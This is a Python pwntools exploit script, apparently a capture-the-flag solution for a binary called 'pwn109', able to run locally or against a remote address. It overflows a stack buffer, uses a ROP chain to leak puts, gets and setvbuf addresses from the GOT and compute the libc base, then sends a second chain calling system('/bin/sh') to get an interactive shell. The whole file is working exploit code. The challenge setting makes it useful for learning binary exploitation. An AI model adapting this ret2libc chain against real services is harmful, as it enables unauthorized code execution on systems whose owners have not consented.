from pwn import *
import sys

fileName = "./pwn109-1644300507645.pwn109_patched"
e = ELF(fileName)
context.arch = "amd64"
# i386


libc = ELF("libc.so.6")

# shell = asm(shellcraft.sh())
# pop_rdi = next(e.search(asm('pop rdi; ret')))
# pop_rsi = next(e.search(asm('pop rsi; ret')))
# ret = next(e.search(asm('ret')))
context.log_level = "DEBUG"

# e.addres = leak - e.sym.main
# printf_offset = libc.sym['printf']
# system_offset = libc.sym['system']

# rop = ROP(libc)

# pop_rdi = rop.find_gadget(["pop rdi", "ret"])[0]


if "r" in sys.argv:
    p = remote("10.114.154.168", 9009)
else:
    p = process(fileName)


if "d" in sys.argv:
    gdb.attach(
        p,
        """
        b *main
    """,
    )
    pause()

ret_rop = 0x000000000040101A
pop_rdi_rop = 0x00000000004012A3


payload = b"a" * 40
payload += p64(pop_rdi_rop) + p64(e.got.puts) + p64(e.plt.puts)
payload += p64(pop_rdi_rop) + p64(e.got.gets) + p64(e.plt.puts)
payload += p64(pop_rdi_rop) + p64(e.got.setvbuf) + p64(e.plt.puts)
payload += p64(ret_rop)
payload += p64(e.sym["main"])

p.recvuntil(b"ahead")
p.recv()  # for the last emoji
p.sendline(payload)


# our output like this \x34\x12\xef\xbe\xad\xde\x00\x00 but with u64 and print with hex becmoe like this 0xdeadbeef1234
leak_puts = u64(p.recv(7)[:-1].ljust(8, b"\x00"))
leak_gets = u64(p.recv(7)[:-1].ljust(8, b"\x00"))
leak_setvbuf = u64(p.recv(7)[:-1].ljust(8, b"\x00"))


print(hex(leak_gets), "gets")
print(hex(leak_puts), "puts")
print(hex(leak_setvbuf), "setvbuf")


libc.address = leak_puts - libc.sym["puts"]
log.info(f"libc base: {hex(libc.address)}")

payload = b"a" * 40
payload += p64(ret_rop)
payload += p64(ret_rop)
payload += p64(pop_rdi_rop)
payload += p64(next(libc.search(b"/bin/sh\x00")))
payload += p64(libc.sym["system"])


p.recvuntil(b"ahead")
p.recv()
p.sendline(payload)
p.interactive()
